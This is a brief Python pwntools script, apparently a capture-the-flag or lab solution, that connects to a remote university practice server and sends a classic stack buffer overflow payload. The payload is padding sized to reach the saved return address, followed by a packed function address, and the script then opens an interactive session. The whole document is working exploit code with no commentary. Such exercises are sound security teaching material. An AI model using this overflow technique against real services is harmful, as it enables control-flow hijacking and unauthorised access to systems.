from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23154

s = remote(SERVER, PORT, timeout=9999)

buffer = 0xffffcf76

return_address = 0xffffcf8c

offset = return_address - buffer

function_address = 0x80486f1

payload = b'A' * offset + p32(function_address)

s.sendline(payload)

s.interactive()